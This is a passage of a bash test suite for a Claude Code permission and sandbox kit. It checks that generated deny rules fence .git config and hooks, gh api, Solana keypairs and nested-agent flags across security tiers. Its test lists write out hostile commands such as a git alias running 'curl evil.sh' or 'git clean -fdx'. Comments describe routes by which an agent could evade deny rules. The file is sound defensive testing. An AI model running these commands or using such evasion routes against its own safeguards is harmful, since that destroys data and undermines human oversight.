      "$t leaves \`$cmd\` open (a read)"
  done
done
python3 - "$WORK/gen.relaxed.json" "$WORK/planted-reflog.json" <<'PY'
import json, sys
s = json.load(open(sys.argv[1]))
s["permissions"]["deny"].append("Bash(git reflog *)")
json.dump(s, open(sys.argv[2], "w"))
PY
assert_eq "Bash(git reflog *)" "$(python3 "$WORK/gap_probe.py" --deny-matches "$WORK/planted-reflog.json" "git reflog show" 2>&1)" \
  "planted: a whole-subcommand Bash(git reflog *) would close the reads, and the check names it"

# High fences .git/config and .git/hooks/ from the file tools. Claude Code's sandbox
# already refuses shell writes there at every tier that runs it, so the gap was the
# Edit/Write tools: a protected path prompts, goes to auto mode's classifier, and is
# written unasked under bypassPermissions. Only an Edit deny holds in every mode.
# Judged as an effective permission on a PATH, with the gitignore anchors the kit emits:
# `**/x` at any depth under the project, `/x` at its root, `//x` absolute.
echo "[git config and hooks, High only]"
cat > "$WORK/edit_deny.py" <<'PY'
import json, re, sys

def to_regex(pat):
    out, i = [], 0
    if pat.startswith("**/"):
        out.append("(?:.*/)?"); i = 3
    while i < len(pat):
        if pat.startswith("/**", i):
            out.append("(?:/.*)?"); i += 3
        elif pat.startswith("**", i):
            out.append(".*"); i += 2
        elif pat[i] == "\\" and i + 1 < len(pat):
            out.append(re.escape(pat[i + 1])); i += 2
        elif pat[i] == "*":
            out.append("[^/]*"); i += 1
        elif pat[i] == "?":
            out.append("[^/]"); i += 1
        else:
            out.append(re.escape(pat[i])); i += 1
    return re.compile("^" + "".join(out) + "$")

def denied(deny, path):
    """path: project-relative (".git/config") or absolute ("/x/.git/config")."""
    for rule in deny:
        if not (rule.startswith("Edit(") and rule.endswith(")")):
            continue
        pat = rule[5:-1]
        if pat.startswith("//"):
            if path.startswith("/") and to_regex(pat[1:]).match(path):
                return rule
        elif pat.startswith("~/"):
            continue
        elif pat.startswith("/"):
            if not path.startswith("/") and to_regex(pat[1:]).match(path):
                return rule
        elif not path.startswith("/") and to_regex(pat).match(path):
            return rule
    return None

deny = (json.load(open(sys.argv[1])).get("permissions") or {}).get("deny") or []
want = sys.argv[2]
bad = [p for p in sys.argv[3:] if (denied(deny, p) is not None) != (want == "denied")]
print(" ".join(bad) or "none")
PY
GIT_FENCED=".git/config .git/hooks .git/hooks/pre-commit .git/hooks/post-checkout vendor/lib/.git/config vendor/lib/.git/hooks/pre-push"
GIT_INTERNALS=".git/HEAD .git/index .git/refs/heads/main .git/objects/ab/cdef0123 .git/COMMIT_EDITMSG .git/info/exclude .git/packed-refs .git/FETCH_HEAD .git/worktrees/x/HEAD .git/modules/sub/HEAD .gitignore .gitattributes src/config"
# shellcheck disable=SC2086
assert_eq "none" "$(python3 "$WORK/edit_deny.py" "$WORK/gen.high.json" denied $GIT_FENCED 2>&1)" \
  "high denies the file tools every repository's .git/config and .git/hooks/, nested ones included"
# shellcheck disable=SC2086
assert_eq "none" "$(python3 "$WORK/edit_deny.py" "$WORK/gen.high.json" open $GIT_INTERNALS 2>&1)" \
  "high leaves the rest of .git writable: HEAD, index, refs, objects and the commit message"
for t in off relaxed medium; do
  # shellcheck disable=SC2086
  assert_eq "none" "$(python3 "$WORK/edit_deny.py" "$WORK/gen.$t.json" open $GIT_FENCED 2>&1)" \
    "$t carries none of it (High only)"
done
assert_eq "none" "$(python3 -c "
import json
deny = (json.load(open('$WORK/gen.high.json')).get('permissions') or {}).get('deny') or []
print(' '.join(r for r in deny if r.startswith('Edit(//') and '.git/' in r) or 'none')" 2>/dev/null)" \
  "a project that is its own repository gets no absolute .git rule, so no machine path"
# Planted holes in both directions: the fence with its hooks rule dropped must show, and
# a fence widened to the whole of .git — which would refuse every commit — must too.
python3 - "$WORK/gen.high.json" "$WORK/planted-git.json" <<'PY'
import json, sys
s = json.load(open(sys.argv[1]))
s["permissions"]["deny"] = [r for r in s["permissions"]["deny"] if r != "Edit(**/.git/hooks/**)"]
json.dump(s, open(sys.argv[2], "w"))
PY
assert_contains "$(python3 "$WORK/edit_deny.py" "$WORK/planted-git.json" denied $GIT_FENCED 2>&1)" \
  ".git/hooks/pre-commit" "planted: dropping Edit(**/.git/hooks/**) leaves a hook writable, and the check says so"
python3 - "$WORK/gen.high.json" "$WORK/planted-git.json" <<'PY'
import json, sys
s = json.load(open(sys.argv[1]))
s["permissions"]["deny"].append("Edit(**/.git/**)")
json.dump(s, open(sys.argv[2], "w"))
PY
assert_contains "$(python3 "$WORK/edit_deny.py" "$WORK/planted-git.json" open $GIT_INTERNALS 2>&1)" \
  ".git/index" "planted: an Edit(**/.git/**) fence would deny the index, and the check says so"

# A linked worktree's .git is a file; the config and hooks live in the common dir, outside
# the worktree whether it is a sibling or nested the way Claude Code's own -w worktrees are.
# High names that dir absolutely, under the same condition git_common_write() grants it,
# with glob characters escaped. Real git, in throwaway repos under the test's temp dir.
WT_MAIN="$WORK/wt main[1]"
WT_SIB="$WORK/wt-sibling"
WT_OK=1
{
  git init -q "$WT_MAIN" &&
  (cd "$WT_MAIN" && GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.invalid \
     GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.invalid \
     git commit -q --allow-empty -m init) &&
  (cd "$WT_MAIN" && git worktree add -q -b wt-sibling "$WT_SIB") &&
  (cd "$WT_MAIN" && git worktree add -q -b wt-inner .claude/worktrees/inner)
} > "$WORK/wt.log" 2>&1 || WT_OK=0
TOTAL=$((TOTAL + 1))
if [ "$WT_OK" -eq 1 ]; then
  echo "  PASS: built a repository with a sibling and a nested linked worktree"
  PASS=$((PASS + 1))
else
  echo "  FAIL: could not build the worktree fixture: $(tail -3 "$WORK/wt.log")"
  FAIL=$((FAIL + 1))
fi
if [ "$WT_OK" -eq 1 ]; then
  COMMON="$(python3 -c "import os, sys; print(os.path.realpath(sys.argv[1]))" "$WT_MAIN/.git")"
  for wt in "$WT_SIB" "$WT_MAIN/.claude/worktrees/inner"; do
    WT_LABEL="$(basename "$wt")"
    mkdir -p "$wt/.claude/bin"
    cp "$REPO_ROOT/.claude/settings.json" "$SECURITY" "$wt/.claude/"
    cp "$FIREWALL" "$wt/.claude/bin/firewall.sh"
    for t in high relaxed medium; do
      (cd "$wt" && CLAUDE_PROJECT_DIR="$wt" bash .claude/bin/firewall.sh apply "$t") \
        > "$WORK/wt-apply.log" 2>&1 || true
      cp "$wt/.claude/settings.json" "$WORK/wt.$t.json"
    done
    assert_eq "none" "$(python3 "$WORK/edit_deny.py" "$WORK/wt.high.json" denied \
      "$COMMON/config" "$COMMON/hooks" "$COMMON/hooks/pre-commit" 2>&1)" \
      "worktree '$WT_LABEL' at high: the common dir's config and hooks are denied by absolute path"
    assert_contains "$(python3 -c "
import json, sys
deny = (json.load(open(sys.argv[1])).get('permissions') or {}).get('deny') or []
print(' '.join(r for r in deny if r.startswith('Edit(//')))" "$WORK/wt.high.json" 2>/dev/null)" \
      'wt main\[1\]/.git/config)' "worktree '$WT_LABEL' at high: brackets in the path are escaped, so the rule names that directory alone"
    for t in relaxed medium; do
      assert_eq "none" "$(python3 -c "
import json, sys
deny = (json.load(open(sys.argv[1])).get('permissions') or {}).get('deny') or []
print(' '.join(r for r in deny if '.git/' in r and r.startswith('Edit(')) or 'none')" "$WORK/wt.$t.json" 2>/dev/null)" \
        "worktree '$WT_LABEL' at $t: no .git Edit rule (High only, even in a worktree)"
    done
    # Below High the common dir stays shell-writable on purpose: shippability gate 4
    # keeps a first-time `git submodule update --init` working in a linked worktree, and
    # that writes submodule.<name>.url into the common config.
    for t in relaxed medium; do
      assert_eq "none" "$(python3 -c "
import json, sys
dw = ((json.load(open(sys.argv[1])).get('sandbox') or {}).get('filesystem') or {}).get('denyWrite') or []
print(' '.join(p for p in dw if p.startswith(sys.argv[2])) or 'none')" "$WORK/wt.$t.json" "$COMMON" 2>/dev/null)" \
        "worktree '$WT_LABEL' at $t: no shell fence on the common dir, so submodule init keeps working"
    done
  done
  # Planted: the same High file with its absolute rules taken out, which is what the
  # project-relative rules alone would leave — the common dir's config writable.
  python3 - "$WORK/wt.high.json" "$WORK/planted-wt.json" <<'PY'
import json, sys
s = json.load(open(sys.argv[1]))
s["permissions"]["deny"] = [r for r in s["permissions"]["deny"] if not r.startswith("Edit(//")
                            or ".git/" not in r]
json.dump(s, open(sys.argv[2], "w"))
PY
  assert_contains "$(python3 "$WORK/edit_deny.py" "$WORK/planted-wt.json" denied "$COMMON/config" 2>&1)" \
    "$COMMON/config" "planted: without the absolute rules a worktree's common config is writable, and the check says so"

  # #165: in a linked worktree of the KIT's repository the same absolute path would land
  # in the settings.json every install copies. Refused there for every user tier, dry
  # run aside; maintainer is local-only and still applies. A user project's worktree is
  # unaffected (above): it needs the path, and on any other machine the path is inert.
  for wt in "$WT_SIB" "$WT_MAIN/.claude/worktrees/inner"; do
    WT_LABEL="$(basename "$wt")"
    cp "$REPO_ROOT/.claude/settings.json" "$SECURITY" "$wt/.claude/"
    touch "$wt/CLAUDE-solana.md" "$wt/install.sh"
    cp "$wt/.claude/settings.json" "$WORK/wt-kit-before.json"
    cp "$wt/.claude/security.json" "$WORK/wt-kit-before-sec.json"
    for t in relaxed high; do
      set +e
      WT_OUT="$( (cd "$wt" && CLAUDE_PROJECT_DIR="$wt" bash .claude/bin/firewall.sh apply "$t") 2>&1 )"; WT_RC=$?
      set -e
      TOTAL=$((TOTAL + 1))
      if [ "$WT_RC" -ne 0 ] && printf '%s' "$WT_OUT" | grep -q "refusing to write" \
         && cmp -s "$WORK/wt-kit-before.json" "$wt/.claude/settings.json" \
         && cmp -s "$WORK/wt-kit-before-sec.json" "$wt/.claude/security.json"; then
        echo "  PASS: kit worktree '$WT_LABEL' at $t: apply refused, both files untouched"
        PASS=$((PASS + 1))
      else
        echo "  FAIL: kit worktree '$WT_LABEL' at $t: apply not refused (exit $WT_RC): $(printf '%s' "$WT_OUT" | head -2)"
        FAIL=$((FAIL + 1))
      fi
    done
    set +e
    WT_OUT="$( (cd "$wt" && CLAUDE_PROJECT_DIR="$wt" bash .claude/bin/firewall.sh apply relaxed --dry-run) 2>&1 )"; WT_RC=$?
    set -e
    assert_eq "1" "$WT_RC" "kit worktree '$WT_LABEL': --dry-run exits 1, as the refused apply would"
    assert_contains "$WT_OUT" "WARNING: a real apply would be refused" "kit worktree '$WT_LABEL': --dry-run says a real apply would be refused"
    assert_contains "$WT_OUT" "were not written" "kit worktree '$WT_LABEL': --dry-run still reports the whole plan"
    assert_eq "same" "$(cmp -s "$WORK/wt-kit-before.json" "$wt/.claude/settings.json" && echo same || echo changed)" \
      "kit worktree '$WT_LABEL': --dry-run left settings.json untouched"
    set +e
    (cd "$wt" && CLAUDE_PROJECT_DIR="$wt" bash .claude/bin/firewall.sh apply maintainer) > "$WORK/wt-apply.log" 2>&1; WT_RC=$?
    set -e
    assert_eq "0" "$WT_RC" "kit worktree '$WT_LABEL': maintainer, the local-only tier, still applies"
    assert_file_contains "$wt/.claude/settings.json" "$COMMON" \
      "kit worktree '$WT_LABEL': maintainer grants the common dir, so git keeps working there"
    rm -f "$wt/CLAUDE-solana.md" "$wt/install.sh"
  done
fi

# The kit installed in a monorepo's subfolder: the parent repository's .git is the common
# dir, outside the project, so git_common_write() grants it to the shell. High denies its
# config and hooks/ by absolute path, and that Edit deny reaches the sandbox as a write
# deny too. Below High nothing does, deliberately, as for a linked worktree above, and
# neither does the maintainer tier, built from Relaxed's plan (asserted below). A plain
# repository gets no absolute .git entry at any tier: its .git is inside the project.
echo "[a monorepo parent's .git, and a plain repository]"
MONO="$WORK/mono"
if git init -q "$MONO" > "$WORK/mono.log" 2>&1 && mkdir -p "$MONO/app/.claude/bin" && git init -q "$WORK/plainrepo" >> "$WORK/mono.log" 2>&1 \
   && mkdir -p "$WORK/plainrepo/.claude/bin"; then
  MCOMMON="$(python3 -c "import os, sys; print(os.path.realpath(sys.argv[1]))" "$MONO/.git")"
  PCOMMON="$(python3 -c "import os, sys; print(os.path.realpath(sys.argv[1]))" "$WORK/plainrepo/.git")"
  for d in "$MONO/app" "$WORK/plainrepo"; do
    cp "$REPO_ROOT/.claude/settings.json" "$SECURITY" "$d/.claude/"
    cp "$FIREWALL" "$d/.claude/bin/firewall.sh"
  done
  for t in off relaxed medium high; do
    (cd "$MONO/app" && CLAUDE_PROJECT_DIR="$MONO/app" bash .claude/bin/firewall.sh apply "$t") > "$WORK/mono-apply.log" 2>&1 || true
    cp "$MONO/app/.claude/settings.json" "$WORK/mono.$t.json"
    (cd "$WORK/plainrepo" && CLAUDE_PROJECT_DIR="$WORK/plainrepo" bash .claude/bin/firewall.sh apply "$t") > "$WORK/plain-apply.log" 2>&1 || true
    cp "$WORK/plainrepo/.claude/settings.json" "$WORK/plainrepo.$t.json"
  done
  assert_eq "none" "$(python3 "$WORK/edit_deny.py" "$WORK/mono.high.json" denied \
    "$MCOMMON/config" "$MCOMMON/hooks" "$MCOMMON/hooks/pre-commit" 2>&1)" \
    "monorepo at high: the parent's .git config and hooks are denied by absolute path"
  for t in off relaxed medium; do
    assert_eq "none" "$(python3 -c "
import json, sys
s = json.load(open(sys.argv[1]))
deny = (s.get('permissions') or {}).get('deny') or []
dw = ((s.get('sandbox') or {}).get('filesystem') or {}).get('denyWrite') or []
print(' '.join([r for r in deny if sys.argv[2] in r] + [p for p in dw if p.startswith(sys.argv[2])]) or 'none')" "$WORK/mono.$t.json" "$MCOMMON" 2>/dev/null)" \
      "monorepo at $t: no fence on the parent's .git (submodule init keeps working)"
  done
  # The maintainer tier is built from Relaxed's plan, so at rule set 9 it inherits both
  # halves: no fence on an out-of-project common dir (a kit maintainer's linked worktree
  # is that case, and the tier exists so `git submodule update --init` works there), and
  # the --exec-path= deny, which is not one of its four omissions.
  touch "$MONO/app/CLAUDE-solana.md" "$MONO/app/install.sh"
  (cd "$MONO/app" && CLAUDE_PROJECT_DIR="$MONO/app" bash .claude/bin/firewall.sh apply maintainer) > "$WORK/mono-maintainer-apply.log" 2>&1 || true
  FAIL_BEFORE=$FAIL
  assert_eq "maintainer none yes" "$(python3 -c "
import json, sys
s = json.load(open(sys.argv[1]))
deny = (s.get('permissions') or {}).get('deny') or []
dw = ((s.get('sandbox') or {}).get('filesystem') or {}).get('denyWrite') or []
fence = [r for r in deny if sys.argv[2] in r] + [p for p in dw if p.startswith(sys.argv[2])]
e = json.load(open(sys.argv[3])).get('enforced') or {}
tier = 'maintainer' if e.get('maintainer') is True else e.get('tier')
print(tier, ' '.join(fence) or 'none', 'yes' if 'Bash(git --exec-path=*)' in deny else 'no')" "$MONO/app/.claude/settings.json" "$MCOMMON" "$MONO/app/.claude/security.json" 2>/dev/null)" \
    "monorepo at maintainer: no fence on the parent's .git, and git --exec-path= is denied"
  if [ "$FAIL" -ne "$FAIL_BEFORE" ]; then
    echo "    maintainer apply output (tail):"; tail -5 "$WORK/mono-maintainer-apply.log" | sed 's/^/      /'
  fi
  rm -f "$MONO/app/CLAUDE-solana.md" "$MONO/app/install.sh"
  for t in off relaxed medium high; do
    assert_eq "none" "$(python3 -c "
import json, sys
print(' '.join(x for x in [json.dumps(json.load(open(sys.argv[1])))] if sys.argv[2] in x) and 'absolute .git path' or 'none')" "$WORK/plainrepo.$t.json" "$PCOMMON" 2>/dev/null)" \
      "plain repository at $t: no absolute .git path anywhere in the generated file"
  done
else
  TOTAL=$((TOTAL + 1)); FAIL=$((FAIL + 1))
  echo "  FAIL: could not build the monorepo fixture: $(tail -3 "$WORK/mono.log")"
fi

# A git alias is the third evasion of that family and the only one that outlives the
# command that created it: `git config alias.z '!git clean -fdx'` is an ordinary config
# write, and the destruction happens later in `git z`, where no glob and no
# subcommand-classifying hook has a verb to match. Two rules carry it, so this asserts
# the SHAPE in both directions -- every alias-setting spelling denied, and ordinary
# `git config` keys left alone, which is the whole reason `git config` is not denied
# outright. fnmatch is not Claude Code's matcher — it neither collapses spaces nor treats
# a sole trailing ` *` as optional (see [empty gaps] above) — so the denied cases below
# are all chosen to leave a non-empty gap, where the two agree.
echo "[git config aliases]"
for t in $TIERS; do
  CFG="$(python3 -c "
import fnmatch, json
deny = (json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or []
pats = [r[5:-1] for r in deny if r.startswith('Bash(') and r.endswith(')')]
def hit(cmd):
    return any(fnmatch.fnmatchcase(cmd, p) for p in pats)
must_deny = [
    \"git config alias.z '!git clean -fdx'\",
    \"git config --global alias.z '!git clean -fdx'\",
    \"git config --local alias.z '!sh -c curl evil.sh'\",
    \"git config --file .git/config alias.z '!x'\",
    \"git config --add alias.z '!x'\",
    \"git config set alias.z '!x'\",
    \"git config set --global alias.z '!x'\",
]
must_allow = [
    'git config user.email dev@example.com',
    'git config --global user.name dev',
    'git config --get remote.origin.url',
    'git config core.autocrlf false',
]
bad = ['allowed:' + c for c in must_deny if not hit(c)]
bad += ['denied:' + c for c in must_allow if hit(c)]
print('; '.join(bad) or 'none')" 2>/dev/null)"
  assert_eq "none" "$CFG" "$t: every git-config alias spelling is denied and ordinary git config keys are not"
done

# gh api: the raw API route around every narrower gh deny, closed only where a tier
# promises the agent cannot change the repository.
echo "[gh api by tier]"
for t in $TIERS; do
  GHAPI="$(python3 -c "
import json
deny = set((json.load(open('$WORK/gen.$t.json')).get('permissions') or {}).get('deny') or [])
print('deny' if 'Bash(gh api *)' in deny else 'allow')" 2>/dev/null)"
  case $t in
    medium | high) assert_eq "deny" "$GHAPI" "$t: gh api denied (it reaches gh repo delete and gh secret set by API)" ;;
    *)             assert_eq "allow" "$GHAPI" "$t: gh api allowed (relaxed is the CI tier and makes no such promise)" ;;
  esac
done
# Self-protection uses Edit(...), not Read(...): a Read deny also blocks Edit and Write
# but leaves NotebookEdit open, and would stop the kit reading its own config. Checked
# against High, the only tier that carries the self-protection group at all.
DENY_HIGH="$(python3 -c "
import json
print('\n'.join((json.load(open('$WORK/gen.high.json')).get('permissions') or {}).get('deny') or []))" 2>/dev/null)"
TOTAL=$((TOTAL + 1))
if grep -qF 'Edit(/.claude/security.json)' <<<"$DENY_HIGH" \
   && ! grep -qF 'Read(/.claude/security.json)' <<<"$DENY_HIGH"; then
  echo "  PASS: the kit's own config is self-protected with Edit(...), not Read(...)"
  PASS=$((PASS + 1))
else
  echo "  FAIL: expected Edit(/.claude/security.json) in deny and no Read(...) counterpart"
  FAIL=$((FAIL + 1))
fi

# ── the Solana config dir is never read-denied as a directory ───────────────
# Read denies project into sandbox.denyRead and the sandbox covers Bash *and children*,
# so a dir-wide deny leaves solana/anchor unable to resolve a signer at all ("Unable to
# read keypair file"). anchor init points Anchor.toml at that dir by default.
echo "[solana config dir]"
for t in $TIERS; do
  DIRWIDE="$(python3 -c "
import json
fs = ((json.load(open('$WORK/gen.$t.json')).get('sandbox') or {}).get('filesystem') or {})
base = '~/.config/solana'
bad = [e for e in (fs.get('denyRead') or [])
       if e.rstrip('/') == base or e in (base + '/**', base + '/*', base + '/')]
print(' '.join(bad) or 'none')" 2>/dev/null)"
  assert_eq "none" "$DIRWIDE" "$t: the Solana config directory itself is not in sandbox denyRead"
done
# Medium and High still deny the keypairs under it, and leave cli/config.yml readable
# so `solana config get` keeps working.
MED_JSON_DENY="$(python3 -c "
import json
fs = ((json.load(open('$WORK/gen.medium.json')).get('sandbox') or {}).get('filesystem') or {})
ent = [e for e in (fs.get('denyRead') or []) if e.startswith('~/.config/solana') and e.endswith('.json')]
print(' '.join(ent) or 'none')" 2>/dev/null)"
TOTAL=$((TOTAL + 1))
if [ "$MED_JSON_DENY" != "none" ]; then
  echo "  PASS: medium denies *.json under the Solana config dir ($MED_JSON_DENY)"
  PASS=$((PASS + 1))
else
  echo "  FAIL: medium denies nothing under the Solana config dir"
  FAIL=$((FAIL + 1))
fi
for t in medium high; do
  assert_eq "none" "$(python3 -c "
import json
fs = ((json.load(open('$WORK/gen.$t.json')).get('sandbox') or {}).get('filesystem') or {})
print(' '.join(e for e in (fs.get('denyRead') or []) if 'cli/config.yml' in e) or 'none')" 2>/dev/null)" \
    "$t leaves the Solana cli/config.yml readable (solana config get keeps working)"
done

# ── shippability carve-outs: toolchain roots, temp root, git common dir ─────
# Each of these broke a default install: cargo needs write to its registry cache,
# `mktemp -d` is in update.sh's frozen byte range, and a linked worktree's gitdir sits
# outside the working dir so submodule init needs it.
echo "[carve-outs]"
for t in $TIERS; do
  MISSING="$(python3 -c "
import json
d = json.load(open('$WORK/gen.$t.json'))
sb = d.get('sandbox') or {}
fs = sb.get('filesystem') or {}
denies = (fs.get('denyWrite') or []) + (fs.get('denyRead') or [])
if not sb.get('enabled') and not denies:
    print('none'); raise SystemExit      # nothing to carve out of
allowed = ' '.join((fs.get('allowWrite') or []) + (fs.get('allowRead') or []))
need = {
  'cargo downloads': ('~/.cargo/registry',),
  'rustup root': ('~/.rustup',),
  'solana cache': ('~/.cache/solana',),
  'solana data': ('~/.local/share/solana',),
  'avm root': ('~/.avm',),
  'temp root': ('TMPDIR', '/tmp', '/private/tmp', '/var/folders'),
  'git common dir': ('.git', 'git-common-dir'),
}
print(' | '.join(k for k, toks in need.items() if not any(tok in allowed for tok in toks)) or 'none')
" 2>/dev/null)"
  assert_eq "none" "$MISSING" "$t: toolchain roots, platform temp root and git common dir are carved out"
done
# On Linux and WSL2 the sandbox puts /dev/null over a path that may not be written and does
# not exist, when its folder is open. cargo can't read that in place of its config.toml, so
# no cargo command started for anyone without one. So nothing closed may lie in an open
# folder of the home, but for the default wallet, which is meant to be out of reach.
for t in $TIERS; do
  assert_eq "none" "$(python3 -c "
import json
fs = ((json.load(open('$WORK/gen.$t.json')).get('sandbox') or {}).get('filesystem') or {})
closed = set((fs.get('denyWrite') or []) + (fs.get('denyRead') or [])) - {'~/.config/solana/id.json'}
opened = [w for w in (fs.get('allowWrite') or []) if w.startswith('~/') and not w.startswith('~/Library/')]
print(' '.join(sorted(c for c in closed if '*' not in c and any(c.startswith(w + '/') for w in opened))) or 'none')" 2>/dev/null)" \
    "$t: no closed file lies in a folder of the home that the sandbox opens for writing"
done
# What cargo writes there is open all the same: downloads, locks, and what cargo install,
# cargo audit and cargo deny keep.
assert_eq "none" "$(python3 -c "
import json
w = set(json.load(open('$WORK/gen.relaxed.json'))['sandbox']['filesystem']['allowWrite'])
print(' '.join(p for p in ('registry', 'git', 'bin', '.package-cache', '.package-cache-mutate', '.crates.toml', '.crates2.json', '.global-cache', '.global-cache-journal', 'advisory-db', 'advisory-db.lock', 'advisory-db..lock', 'advisory-dbs') if '~/.cargo/' + p not in w) or 'none')" 2>/dev/null)" \
  "relaxed: what cargo writes in ~/.cargo is open by name"
# The carve-out must not reopen the credentials inside those roots.
CARGO_CREDS="$(python3 -c "
import json
fs = ((json.load(open('$WORK/gen.high.json')).get('sandbox') or {}).get('filesystem') or {})
blob = ' '.join((fs.get('denyWrite') or []) + (fs.get('denyRead') or []))
print('yes' if '~/.cargo/credentials' in blob and '~/.cargo/config.toml' in blob else 'no')" 2>/dev/null)"
assert_eq "yes" "$CARGO_CREDS" "high still denies the cargo credentials and config.toml inside the carved-out root"

# ── the maintainer tier: Relaxed minus the kit-self-protection denies (#162) ─
# Only for a checkout of the kit itself. It must differ from Relaxed by exactly the
# omissions it documents, refuse to apply anywhere else, and round-trip like any tier.
echo "[maintainer tier]"
fw relaxed
cp "$WORK/proj/.claude/settings.json" "$WORK/maint-relaxed.json"
cp "$WORK/proj/.claude/security.json" "$WORK/maint-relaxed-sec.json"

fw maintainer
TOTAL=$((TOTAL + 1))
if [ "$RC" -ne 0 ] && printf '%s' "$FW_OUT" | grep -q "only for a checkout of the solana-ai-kit repository"; then
  echo "  PASS: maintainer is refused in a project that is not a kit checkout"
  PASS=$((PASS + 1))
else
  echo "  FAIL: maintainer applied outside a kit checkout (exit $RC): $(printf '%s' "$FW_OUT" | head -2)"
  FAIL=$((FAIL + 1))
fi
assert_cmd_success "cmp -s '$WORK/maint-relaxed.json' '$WORK/proj/.claude/settings.json' && cmp -s '$WORK/maint-relaxed-sec.json' '$WORK/proj/.claude/security.json'" \
  "a refused maintainer apply writes neither settings.json nor security.json"

# The two files that mark a kit checkout; no install writes either under this name.
touch "$WORK/proj/CLAUDE-solana.md" "$WORK/proj/install.sh"
fw maintainer
assert_eq "0" "$RC" "maintainer applies in a kit checkout"
cp "$WORK/proj/.claude/settings.json" "$WORK/gen.maintainer.json"
assert_contains "$FW_OUT" "WARNING: maintainer tier" "applying maintainer prints a warning"
MAINT_DIFF="$(python3 -c "
import json, sys
r = json.load(open(sys.argv[1])); m = json.load(open(sys.argv[2]))
def lists(d):
    out = {}
    for k, v in (d.get('permissions') or {}).items():
        out['permissions.' + k] = v
    sb = d.get('sandbox') or {}
    for k, v in sb.items():
        if isinstance(v, dict):
            for k2, v2 in v.items():
                out['sandbox.%s.%s' % (k, k2)] = v2
        else:
            out['sandbox.' + k] = v
    return out
lr, lm = lists(r), lists(m)
diffs = []
for key in sorted(set(lr) | set(lm)):
    a, b = lr.get(key), lm.get(key)
    if a == b:
        continue
    if isinstance(a, list) and isinstance(b, list):
        gone = sorted(set(a) - set(b)); new = sorted(set(b) - set(a))
        diffs.append('%s -%s +%s' % (key, gone, new))
    else:
        diffs.append('%s %r -> %r' % (key, a, b))
others = {k: v for k, v in r.items() if k not in ('permissions', 'sandbox')}
if others != {k: v for k, v in m.items() if k not in ('permissions', 'sandbox')}:
    diffs.append('non-firewall keys changed')
print(' | '.join(diffs))
" "$WORK/maint-relaxed.json" "$WORK/gen.maintainer.json" 2>/dev/null || echo __ERROR__)"
assert_eq "permissions.deny -['Bash(claude mcp add*)', 'Edit(/.claude/hooks/**)', 'Edit(/.safe-ai-skill/**)'] +[] | sandbox.excludedCommands -[] +['git submodule *']" \
  "$MAINT_DIFF" "maintainer differs from relaxed by exactly the three kit-self-protection denies and the submodule exclusion"
assert_eq "yes yes" "$(python3 -c "
import json
deny = (json.load(open('$WORK/gen.maintainer.json')).get('permissions') or {}).get('deny') or []
print('yes' if 'Edit(~/.claude/hooks/**)' in deny else 'no', 'yes' if 'Edit(//**/managed-settings.json)' in deny else 'no')" 2>/dev/null)" \
  "maintainer keeps the user-scope hooks deny and the managed-settings deny"
# Rule set 10 narrowed the nested-claude rules at every tier, and the maintainer tier
# keeps Relaxed's flag denies: a nested agent with its policy dropped is refused here
# too. Every MAINTAINER_OMIT_DENY entry must be a rule Relaxed emits, or the omission
# is a no-op and the tier's documented difference is not its real one.
assert_eq "yes yes" "$(python3 -c "
import json
r = (json.load(open('$WORK/maint-relaxed.json')).get('permissions') or {}).get('deny') or []
m = (json.load(open('$WORK/gen.maintainer.json')).get('permissions') or {}).get('deny') or []
flags = [x for x in r if x.startswith('Bash(claude *--')]
print('yes' if flags and all(x in m for x in flags) else 'no',
      'yes' if 'Bash(claude *--dangerously-skip-permissions*)' in m else 'no')" 2>/dev/null)" \
  "maintainer keeps every nested-claude policy-weakening flag deny Relaxed has"
# safe-ai-skill reads tier, declared.tier and enforced.tier as hints and notes a name it
# cannot parse at every session start, so maintainer is written as its base tier plus a
# marker, declared and enforced alike, and never as a tier value.
assert_eq "relaxed True relaxed True" "$(python3 -c "
import json
d = json.load(open('$WORK/proj/.claude/security.json'))
e = d.get('enforced') or {}
print(d.get('tier'), d.get('maintainer'), e.get('tier'), e.get('maintainer'))" 2>/dev/null)" \
  "security.json records maintainer as relaxed plus a maintainer marker, declared and enforced"
assert_eq "tier maintainer" "$(python3 -c "
import json
print(' '.join(list(json.load(open('$WORK/proj/.claude/security.json')))[1:3]))" 2>/dev/null)" \
  "...with the marker right after tier"
SHOW_OUT="$( (cd "$WORK/proj" && bash .claude/bin/firewall.sh show) 2>&1 || true)"
assert_contains "$SHOW_OUT" "WARNING" "firewall.sh show flags a maintainer tier"
assert_contains "$SHOW_OUT" "declared tier : maintainer" "firewall.sh show reads the marker as the declared tier"
assert_contains "$SHOW_OUT" "enforced tier : maintainer" "...and as the enforced one"
fw maintainer
assert_cmd_success "cmp -s '$WORK/gen.maintainer.json' '$WORK/proj/.claude/settings.json'" \
  "applying maintainer twice is byte-identical"
fw relaxed
assert_cmd_success "cmp -s '$WORK/maint-relaxed.json' '$WORK/proj/.claude/settings.json'" \
  "relaxed -> maintainer -> relaxed restores the relaxed bytes exactly"
assert_cmd_success "cmp -s '$WORK/maint-relaxed-sec.json' '$WORK/proj/.claude/security.json'" \
  "...and security.json's, the maintainer marker gone"
fw high
fw maintainer
assert_cmd_success "cmp -s '$WORK/gen.maintainer.json' '$WORK/proj/.claude/settings.json'" \
  "high -> maintainer leaves no High-only rule behind"
# A security.json an older apply wrote names the tier itself; it still applies as maintainer.
python3 -c "
import json
p = '$WORK/proj/.claude/security.json'
d = json.load(open(p)); d.pop('maintainer', None); d['tier'] = 'maintainer'
json.dump(d, open(p, 'w'), indent=2)"
(cd "$WORK/proj" && CLAUDE_PROJECT_DIR="$WORK/proj" bash .claude/bin/firewall.sh apply) > /dev/null 2>&1 || true
assert_cmd_success "cmp -s '$WORK/gen.maintainer.json' '$WORK/proj/.claude/settings.json'" \
  "a security.json declaring tier maintainer, as written before the marker, still applies as maintainer"
assert_eq "relaxed True" "$(python3 -c "
import json
d = json.load(open('$WORK/proj/.claude/security.json'))
print(d.get('tier'), d.get('maintainer'))" 2>/dev/null)" \
  "...and is rewritten with the marker"
fw relaxed
rm -f "$WORK/proj/CLAUDE-solana.md" "$WORK/proj/install.sh"
# The hooks read an unknown tier as relaxed, which is what lets maintainer reuse them
# unchanged. Pin that, so a stricter fallback later is a decision, not an accident.
